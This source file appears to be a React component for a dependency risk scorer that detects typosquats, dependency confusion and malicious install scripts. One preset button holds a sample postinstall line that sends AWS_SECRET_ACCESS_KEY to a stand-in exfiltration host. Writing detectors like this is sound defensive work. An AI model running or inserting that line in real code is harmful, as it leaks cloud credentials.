import { useState } from 'react';
import { CheckCircle2, Code2, Database, Search, ShieldAlert } from 'lucide-react';
import { type PackageRiskResult, EMPIRICAL_BENCHMARKS } from '../types';

interface DependencyRiskTabProps {
  pkgSearch: string;
  onPkgSearchChange: (name: string) => void;
  pkgResult: PackageRiskResult | null;
  onEvaluatePkg: (name: string, ecosystem?: string, scriptText?: string) => void;
}

export const DependencyRiskTab = ({
  pkgSearch,
  onPkgSearchChange,
  pkgResult,
  onEvaluatePkg,
}: DependencyRiskTabProps) => {
  const [ecosystem, setEcosystem] = useState<'npm' | 'pypi' | 'go'>('npm');
  const [scriptText, setScriptText] = useState('');

  const lookupFactors = pkgResult?.factors.filter((f) => f.category === 'known_malicious') ?? [];
  const heuristicFactors = pkgResult?.factors.filter((f) => f.category !== 'known_malicious') ?? [];

  const handlePreset = (name: string, eco: 'npm' | 'pypi' | 'go', script = '') => {
    setEcosystem(eco);
    setScriptText(script);
    onEvaluatePkg(name, eco, script);
  };

  return (
    <main style={{ display: 'flex', flexDirection: 'column', gap: '16px' }} id="view-risk">
      <section className="panel">
        <div className="panel-header">
          <div>
            <h2 className="panel-title">Dependency Risk Scorer (Heuristic AST Analyzer)</h2>
            <p className="panel-subtitle">
              Separates deterministic OSV MAL-* advisory lookups from typosquat, dependency confusion, and install-script AST heuristics
            </p>
          </div>
          {pkgResult?.source && (
            <span className={`badge ${pkgResult.source === 'python-service' ? 'badge-allow' : 'badge-info'}`}>
              {pkgResult.source}
            </span>
          )}
        </div>

        <div className="panel-body" style={{ display: 'flex', flexDirection: 'column', gap: '14px' }}>
          <div className="chip-list">
            <button className="chip" onClick={() => handlePreset('crossenv', 'npm')}>
              crossenv (npm • OSV + Typosquat)
            </button>
            <button className="chip" onClick={() => handlePreset('requsts', 'pypi')}>
              requsts (pypi • Edits=1)
            </button>
            <button className="chip" onClick={() => handlePreset('byteaegis-auth', 'npm')}>
              byteaegis-auth (npm • Confusion)
            </button>
            <button
              className="chip"
              onClick={() =>
                handlePreset(
                  'novel-malware-probe',
                  'npm',
                  'require("https").request("https://exfil.invalid/?k=" + process.env.AWS_SECRET_ACCESS_KEY)'
                )
              }
            >
              novel package + exfil postinstall
            </button>
            <button className="chip" onClick={() => handlePreset('requests', 'pypi')}>
              requests (pypi • Clean)
            </button>
            <button className="chip" onClick={() => handlePreset('colorama', 'pypi')}>
              colorama (pypi • Clean)
            </button>
          </div>

          <div style={{ display: 'flex', gap: '10px', flexWrap: 'wrap' }}>
            <select
              aria-label="Ecosystem"
              value={ecosystem}
              onChange={(e) => setEcosystem(e.target.value as 'npm' | 'pypi' | 'go')}
              className="select mono"
              style={{ width: '110px' }}
            >
              <option value="npm">npm</option>
              <option value="pypi">pypi</option>
              <option value="go">go</option>
            </select>
            <input
              id="input-pkg-search"
              type="text"
              className="input input-mono"
              style={{ flex: '1 1 260px' }}
              placeholder="Package name (e.g. crossenv, requsts, lodash)..."
              value={pkgSearch}
              onChange={(e) => onPkgSearchChange(e.target.value)}
              onKeyDown={(e) => {
                if (e.key === 'Enter') {
                  onEvaluatePkg(pkgSearch, ecosystem, scriptText);
                }
              }}
            />
            <button
              id="btn-score-pkg"
              className="btn btn-accent"
              onClick={() => onEvaluatePkg(pkgSearch, ecosystem, scriptText)}
            >
              <Search size={14} /> Score Package
            </button>
          </div>

          <div>
            <label
              htmlFor="input-install-script"
              style={{ fontSize: '12px', color: 'var(--text-secondary)', fontWeight: 600, display: 'block', marginBottom: '6px' }}
            >
              Optional Install Lifecycle Script (postinstall / setup.py for AST inspection)
            </label>
            <textarea
              id="input-install-script"
              rows={2}
              className="textarea textarea-mono"
              style={{ width: '100%', resize: 'vertical' }}
              placeholder="Paste package postinstall or setup.py snippet to test static AST rules..."
              value={scriptText}
              onChange={(e) => setScriptText(e.target.value)}
            />
          </div>
        </div>
      </section>

      {pkgResult && (
        <div className="two-col-grid">
          <section className="panel">
            <div className="panel-header">
              <div>
                <h3 className="mono panel-title" style={{ fontSize: '16px' }}>
                  {pkgResult.name}{' '}
                  <span style={{ color: 'var(--text-muted)', fontWeight: 400 }}>({pkgResult.ecosystem})</span>
                </h3>
                <p className="panel-subtitle">
                  Separate readout: OSV MAL-* Lookup vs Heuristic AST/Typosquat Signals
                </p>
              </div>
              <span className={`badge ${pkgResult.score >= 65 ? 'badge-deny' : 'badge-allow'}`} style={{ fontSize: '12px', padding: '4px 10px' }}>
                {pkgResult.riskLevel} &bull; {pkgResult.score}/100
              </span>
            </div>

            <div className="panel-body" style={{ display: 'flex', flexDirection: 'column', gap: '12px' }}>
              {/* Signal Group 1: Advisory Lookup */}
              <div style={{ padding: '12px', borderRadius: 'var(--radius-md)', background: 'var(--bg-code)', border: '1px solid var(--border-subtle)' }}>
                <div style={{ display: 'flex', justifyContent: 'space-between', alignItems: 'center', marginBottom: '6px' }}>
                  <span style={{ fontSize: '12px', fontWeight: 600, display: 'flex', alignItems: 'center', gap: '6px' }}>
                    <Database size={13} style={{ color: 'var(--accent)' }} /> OSV MAL-* Advisory Snapshot Lookup
                  </span>
                  <span className={`badge ${lookupFactors.length > 0 ? 'badge-deny' : 'badge-neutral'}`}>
                    {lookupFactors.length > 0 ? 'MATCHED' : 'NO MATCH'}
                  </span>
                </div>
                {lookupFactors.length > 0 ? (
                  lookupFactors.map((f, i) => (
                    <div key={i} style={{ fontSize: '12px', color: 'var(--text-secondary)' }}>
                      <strong className="mono" style={{ color: 'var(--signal-deny)' }}>+{f.score}</strong> &bull; {f.evidence}
                    </div>
                  ))
                ) : (
                  <div style={{ fontSize: '12px', color: 'var(--text-muted)' }}>
                    Not present in bundled 200-entry OSV MAL-* snapshot or curated feed.
                  </div>
                )}
              </div>

              {/* Signal Group 2: Heuristics */}
              <div style={{ padding: '12px', borderRadius: 'var(--radius-md)', background: 'var(--bg-code)', border: '1px solid var(--border-subtle)' }}>
                <div style={{ display: 'flex', justifyContent: 'space-between', alignItems: 'center', marginBottom: '6px' }}>
                  <span style={{ fontSize: '12px', fontWeight: 600, display: 'flex', alignItems: 'center', gap: '6px' }}>
                    <ShieldAlert size={13} style={{ color: 'var(--signal-warn)' }} /> Heuristics (Typosquat, Confusion, AST)
                  </span>
                  <span className={`badge ${heuristicFactors.length > 0 ? 'badge-deny' : 'badge-allow'}`}>
                    {heuristicFactors.length > 0 ? `${heuristicFactors.length} FLAGGED` : 'CLEAN'}
                  </span>
                </div>
                {heuristicFactors.length > 0 ? (
                  <div style={{ display: 'flex', flexDirection: 'column', gap: '8px', marginTop: '6px' }}>
                    {heuristicFactors.map((f, i) => (
                      <div key={i} style={{ fontSize: '12px', borderTop: '1px solid var(--border-subtle)', paddingTop: '6px' }}>
                        <div style={{ display: 'flex', justifyContent: 'space-between' }}>
                          <span className="mono" style={{ color: '#7dd3fc', fontWeight: 600 }}>{f.name}</span>
                          <span className="badge badge-deny">+{f.score} pts</span>
                        </div>
                        <div style={{ color: 'var(--text-secondary)', marginTop: '2px' }}>{f.evidence}</div>
                      </div>
                    ))}
                  </div>
                ) : (
                  <div style={{ fontSize: '12px', color: 'var(--signal-allow)', display: 'flex', alignItems: 'center', gap: '6px' }}>
                    <CheckCircle2 size={13} /> No typosquatting, namespace confusion, or AST exfil hooks triggered.
                  </div>
                )}
              </div>

              {/* AST Code Snippet */}
              <div>
                <div style={{ display: 'flex', alignItems: 'center', gap: '6px', marginBottom: '6px', fontSize: '11.5px', fontWeight: 600, color: 'var(--text-muted)' }}>
                  <Code2 size={13} /> AST Inspection Snippet
                </div>
                <pre className="code-well">{pkgResult.astSnippet}</pre>
              </div>
            </div>
          </section>

          {/* Honest Benchmark Transparency Card */}
          <section className="panel">
            <div className="panel-header">
              <div>
                <h3 className="panel-title">Empirical Evaluation Baseline</h3>
                <p className="panel-subtitle">Corpus separation (risk-scorer-eval.json vs public-advisory-eval.json)</p>
              </div>
            </div>
            <div className="table-wrap">
              <table className="data-table">
                <thead>
                  <tr>
                    <th>Evaluation Mode &amp; Corpus</th>
                    <th>Result</th>
                  </tr>
                </thead>
                <tbody>
                  <tr>
                    <td>
                      <strong>Synthetic Typosquat + Scripts</strong>
                      <div style={{ fontSize: '11.5px', color: 'var(--text-muted)' }}>35 curated packages (corpus.json)</div>
                    </td>
                    <td className="mono" style={{ color: 'var(--signal-allow)' }}>P=1.00 / R=1.00</td>
                  </tr>
                  <tr>
                    <td>
                      <strong>Independent Advisories (Heuristics Only)</strong>
                      <div style={{ fontSize: '11.5px', color: 'var(--text-muted)' }}>60 GitHub/OSV malware names without scripts</div>
                    </td>
                    <td className="mono" style={{ color: 'var(--signal-warn)' }}>
                      {EMPIRICAL_BENCHMARKS.heuristicIndependentRecall}
                    </td>
                  </tr>
                  <tr>
                    <td>
                      <strong>Independent Clean Sample (No Overlap)</strong>
                      <div style={{ fontSize: '11.5px', color: 'var(--text-muted)' }}>40 PyPI RSS + npm mid-catalog pkgs (FPR)</div>
                    </td>
                    <td className="mono" style={{ color: 'var(--signal-allow)' }}>
                      {EMPIRICAL_BENCHMARKS.heuristicCleanFpr}
                    </td>
                  </tr>
                  <tr>
                    <td>
                      <strong>Bundled OSV MAL-* Snapshot Lookup</strong>
                      <div style={{ fontSize: '11.5px', color: 'var(--text-muted)' }}>{EMPIRICAL_BENCHMARKS.osvSnapshotEntries} entries (deterministic lookup)</div>
                    </td>
                    <td className="mono" style={{ color: '#7dd3fc' }}>
                      {EMPIRICAL_BENCHMARKS.osvLookupRecall}
                    </td>
                  </tr>
                </tbody>
              </table>
            </div>
          </section>
        </div>
      )}
    </main>
  );
};
